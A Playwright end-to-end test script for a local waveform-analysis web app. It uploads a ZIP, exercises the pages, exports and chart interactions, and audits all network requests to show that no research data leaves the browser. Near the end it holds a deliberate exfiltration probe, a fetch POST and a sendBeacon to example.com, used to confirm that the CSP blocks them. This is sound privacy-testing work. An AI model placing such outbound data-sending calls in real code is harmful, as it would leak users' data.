// End-to-end browser check (optional, needs `npm i -D playwright` and a Chromium/Chrome):
//   npm run build && npm run check:network -- /path/to/experiment.zip [--chrome /path/to/chrome] [--shots out-dir]
//
// 1. Serves dist/ locally with the production security headers (same as vercel.json).
// 2. Uploads the ZIP through the real file input, waits for the analysis, visits every page and triggers exports.
// 3. Records EVERY request made by the page and its worker (including failed/blocked ones) and every
//    CSP violation, then verifies that nothing except the app's own static files was requested.
// The ZIP stays on your machine; nothing is uploaded anywhere.

import { chromium } from 'playwright';
import fs from 'node:fs';
import path from 'node:path';
import { startServer } from './serve.mjs';

const args = process.argv.slice(2);
const zipPath = args.find((a) => /\.zip$/i.test(a));
const opt = (n) => (args.includes(n) ? args[args.indexOf(n) + 1] : undefined);
if (!zipPath) {
  console.error('usage: check:network <experiment.zip> [--chrome path] [--shots dir]');
  process.exit(2);
}
const shots = opt('--shots');
if (shots) fs.mkdirSync(shots, { recursive: true });
const PORT = 4179;
const ORIGIN = `http://localhost:${PORT}`;
const server = startServer(path.resolve('dist'), PORT);

const browser = await chromium.launch({ executablePath: opt('--chrome'), headless: true });
const context = await browser.newContext({ viewport: { width: 1600, height: 1000 }, acceptDownloads: true });
const requests = [];
context.on('request', (r) => requests.push({ url: r.url(), method: r.method(), type: r.resourceType(), body: r.postData()?.length ?? 0 }));
const page = await context.newPage();
page.on('worker', (w) => console.log(`worker started: ${w.url()}`));
const consoleErrors = [];
page.on('console', (m) => {
  if (m.type() === 'error') consoleErrors.push(m.text());
  if (m.text().startsWith('CSP-VIOLATION')) consoleErrors.push(m.text());
});
page.on('pageerror', (e) => consoleErrors.push(`pageerror: ${e.message}`));
await page.addInitScript(() => {
  document.addEventListener('securitypolicyviolation', (e) => console.log(`CSP-VIOLATION ${e.violatedDirective} ${e.blockedURI}`));
});

const step = async (name, fn) => {
  const t = Date.now();
  await fn();
  if (shots) await page.screenshot({ path: path.join(shots, `${name}.png`), fullPage: true });
  console.log(`✓ ${name} (${Date.now() - t} ms)`);
};

await step('01-empty-dashboard', async () => {
  await page.goto(`${ORIGIN}/`);
  await page.getByRole('heading', { name: 'Overview' }).waitFor();
});

await step('02-overview-after-upload', async () => {
  await page.goto(`${ORIGIN}/#/upload`);
  await page.locator('[data-testid="zip-input"]').setInputFiles(zipPath);
  await page.getByText('Analysis Status').waitFor({ timeout: 120000 });
  await page.waitForFunction(() => document.querySelector('[data-testid="summary"]')?.textContent?.includes('Complete'), null, { timeout: 120000 });
  const summary = await page.locator('[data-testid="summary"]').innerText();
  console.log('   summary:', summary.replace(/\s+/g, ' '));
});

const firstFolderHref = await page.locator('a[href^="#/waveform/"]').first().getAttribute('href');
await step('03-folder-detail', async () => {
  await page.goto(`${ORIGIN}/${firstFolderHref}`);
  await page.getByText('Analysis windows for this folder').waitFor();
});
await step('04-group-detail', async () => {
  await page.getByRole('button', { name: 'View Details' }).first().click();
  await page.getByText('Per-file results').waitFor();
});
await step('05-measurement-detail', async () => {
  await page.locator('a[href^="#/measurement/"]').first().click();
  await page.getByText('Signal Analysis — First Echo').waitFor();
  await page.getByText('CH2 waveform').waitFor();
  await page.waitForTimeout(500);
});
for (const [i, p] of ['comparison', 'frequency', 'statistics', 'quality', 'experiments', 'settings', 'upload'].entries()) {
  await step(`${String(6 + i).padStart(2, '0')}-${p}`, async () => {
    await page.goto(`${ORIGIN}/#/${p}`);
    await page.waitForTimeout(400);
  });
}
const downloads = [];
await step('13-export', async () => {
  await page.goto(`${ORIGIN}/#/export`);
  for (const title of ['Group statistics (CSV)', 'All individual results (CSV)', 'Analysis results (Excel .xlsx)', 'Experiment summary (Markdown)']) {
    const card = page.locator('section', { has: page.getByRole('heading', { name: title }) });
    const [d] = await Promise.all([page.waitForEvent('download'), card.getByRole('button', { name: 'Download' }).click()]);
    const out = shots ? path.join(shots, d.suggestedFilename()) : await d.path();
    if (shots) await d.saveAs(out);
    downloads.push({ name: d.suggestedFilename(), path: out });
  }
  const [z] = await Promise.all([page.waitForEvent('download', { timeout: 240000 }), page.getByRole('button', { name: 'Download ZIP' }).click()]);
  const out = shots ? path.join(shots, z.suggestedFilename()) : await z.path();
  if (shots) await z.saveAs(out);
  downloads.push({ name: z.suggestedFilename(), path: out });
});
await step('14-chart-png', async () => {
  await page.goto(`${ORIGIN}/#/overview`);
  const [d] = await Promise.all([page.waitForEvent('download'), page.locator('[data-chart-toolbar]').first().getByRole('button', { name: 'PNG' }).click()]);
  const out = shots ? path.join(shots, d.suggestedFilename()) : await d.path();
  if (shots) await d.saveAs(out);
  downloads.push({ name: d.suggestedFilename(), path: out });
});

// ---- interaction checks (zoom, legend toggle, range selection → folder window, exclusion, persistence, deletion)
const checks = [];
const check = (ok, msg) => {
  checks.push({ ok, msg });
  console.log(`${ok ? '  ✓' : '  ✗'} ${msg}`);
};
await step('15-interactions', async () => {
  await page.goto(`${ORIGIN}/${firstFolderHref}`);
  await page.getByText('Analysis windows for this folder').waitFor();
  const host = page.locator('[role="img"]').first();
  const box = await host.boundingBox();
  // legend toggle
  const legend = host.locator('[data-legend]').first();
  await legend.click();
  check((await legend.getAttribute('opacity')) === '0.35', 'legend click hides a series');
  await legend.click();
  check((await legend.getAttribute('opacity')) === '1', 'second legend click shows it again');
  // zoom (Zoom mode, horizontal drag) changes the x ticks
  const ticksBefore = await host.locator('text[text-anchor="middle"]').allTextContents();
  const toolbar = page.locator('[data-chart-toolbar]').first();
  await toolbar.getByRole('button', { name: 'Zoom', exact: true }).click();
  await page.mouse.move(box.x + box.width * 0.35, box.y + box.height * 0.6);
  await page.mouse.down();
  await page.mouse.move(box.x + box.width * 0.55, box.y + box.height * 0.62, { steps: 5 });
  await page.mouse.up();
  const ticksAfter = await host.locator('text[text-anchor="middle"]').allTextContents();
  check(JSON.stringify(ticksBefore) !== JSON.stringify(ticksAfter), 'box zoom changes the time axis');
  await toolbar.getByRole('button', { name: 'Reset' }).click();
  check(JSON.stringify(await host.locator('text[text-anchor="middle"]').allTextContents()) === JSON.stringify(ticksBefore), 'Reset restores the axes');
  // range selection → common window for the folder
  await toolbar.getByRole('button', { name: 'Select range' }).click();
  await page.mouse.move(box.x + box.width * 0.3, box.y + box.height * 0.6);
  await page.mouse.down();
  await page.mouse.move(box.x + box.width * 0.7, box.y + box.height * 0.6, { steps: 5 });
  await page.mouse.up();
  const selText = await page.getByText(/^Selection: \d/).first().innerText();
  check(/Selection: [\d.]+–[\d.]+ µs/.test(selText), `range selected (${selText})`);
  await page.getByRole('button', { name: 'Set from selection' }).first().click();
  await page.waitForFunction(() => !document.body.innerText.includes('Analysing'), null, { timeout: 60000 });
  await page.waitForTimeout(800);
  const rowText = await page.getByText('Common analysis window').locator('..').locator('..').innerText();
  check(/µs/.test(rowText) && !/\bauto\b/.test(rowText.split('\n')[0] ?? ''), 'common window applied to folder');
  await page.locator('a[href^="#/waveform/"]').first(); // still on page
  await page.getByRole('button', { name: 'View Details' }).first().click();
  await page.locator('a[href^="#/measurement/"]').first().click();
  await page.getByText('window: folder-common').waitFor({ timeout: 30000 });
  check(true, 'measurement uses the folder-common window after re-analysis');
  // undo the common window
  await page.goto(`${ORIGIN}/${firstFolderHref}`);
  await page.getByRole('button', { name: 'Reset to auto' }).first().click();
  await page.waitForTimeout(1500);
  // exclusion updates n
  await page.getByRole('button', { name: 'View Details' }).first().click();
  await page.getByText('Per-file results').waitFor();
  const sub0 = await page.locator('h1').locator('..').locator('p').first().innerText();
  await page.locator('input[aria-label^="Use "]').first().uncheck();
  await page.waitForFunction((s0) => document.querySelector('h1')?.parentElement?.querySelector('p')?.textContent !== s0, sub0, { timeout: 60000 });
  const sub1 = await page.locator('h1').locator('..').locator('p').first().innerText();
  check(/4 valid/.test(sub1), `excluding one file updates valid n (${sub1.split('·').slice(1, 3).join('·').trim()})`);
  await page.locator('input[aria-label^="Use "]').first().check();
  await page.waitForTimeout(1500);
  // persistence: reload → stored experiment is listed and can be reopened
  await page.goto(`${ORIGIN}/#/experiments`);
  await page.reload();
  await page.getByText('Stored experiments (1)').waitFor({ timeout: 30000 });
  check(true, 'experiment record persisted in IndexedDB across reload');
  await page.getByRole('button', { name: 'Open', exact: true }).first().click();
  await page.waitForFunction(() => document.querySelector('[data-testid="summary"]')?.textContent?.includes('Complete'), null, { timeout: 120000 });
  check(true, 'stored experiment re-opened from IndexedDB (original ZIP re-analysed)');
  // deletion
  await page.goto(`${ORIGIN}/#/experiments`);
  page.once('dialog', (d) => d.accept());
  await page.getByRole('button', { name: 'Delete', exact: true }).first().click();
  await page.getByText('Stored experiments (0)').waitFor({ timeout: 30000 });
  check(true, 'user can delete the stored experiment');
});

// Prove the CSP blocks outbound connections even if code tried
const probe = await page.evaluate(async () => {
  const results = {};
  try {
    await fetch('https://example.com/collect', { method: 'POST', body: 'x' });
    results.fetch = 'NOT BLOCKED';
  } catch (e) {
    results.fetch = `blocked (${e.name})`;
  }
  results.beacon = navigator.sendBeacon('https://example.com/beacon', 'x') ? 'queued?' : 'refused';
  return results;
});
await page.waitForTimeout(500);

await browser.close();
server.close();

// ---- verdict
const allowed = new Set(['/', '/index.html', '/app.js', '/worker.js', '/styles.css']);
const external = requests.filter((r) => !r.url.startsWith(ORIGIN) && !r.url.startsWith('blob:') && !r.url.startsWith('data:'));
const unexpectedLocal = requests.filter((r) => r.url.startsWith(ORIGIN) && !allowed.has(new URL(r.url).pathname));
const withBody = requests.filter((r) => r.method !== 'GET' || r.body > 0);
console.log('\n=== Network report ===');
const counted = {};
for (const r of requests) {
  const k = `${r.method} ${r.url.startsWith(ORIGIN) ? new URL(r.url).pathname : r.url.split('?')[0].slice(0, 60)} [${r.type}]`;
  counted[k] = (counted[k] ?? 0) + 1;
}
for (const [k, n] of Object.entries(counted)) console.log(`  ${n}× ${k}`);
console.log(`total requests: ${requests.length}; external: ${external.length}; non-GET or with body: ${withBody.length}; unexpected same-origin paths: ${unexpectedLocal.length}`);
console.log('deliberate exfiltration probe from page context:', probe);
console.log('downloads:', downloads.map((d) => `${d.name} (${fs.statSync(d.path).size} B)`).join(', '));
console.log(`console errors / CSP violations: ${consoleErrors.length}`);
for (const e of consoleErrors) console.log('  ', e);
// The probe itself is expected to produce CSP violations; everything else must be clean.
const unexpectedErrors = consoleErrors.filter((e) => !e.includes('example.com'));
const failedChecks = checks.filter((c) => !c.ok);
console.log(`interaction checks: ${checks.length - failedChecks.length}/${checks.length} passed`);
const ok = failedChecks.length === 0 && external.filter((r) => !r.url.includes('example.com')).length === 0 && withBody.filter((r) => !r.url.includes('example.com')).length === 0 && unexpectedLocal.length === 0 && unexpectedErrors.length === 0 && !probe.fetch.startsWith('NOT');
console.log(ok ? '\nRESULT: PASS — no research data left the browser' : '\nRESULT: FAIL');
process.exit(ok ? 0 : 1);
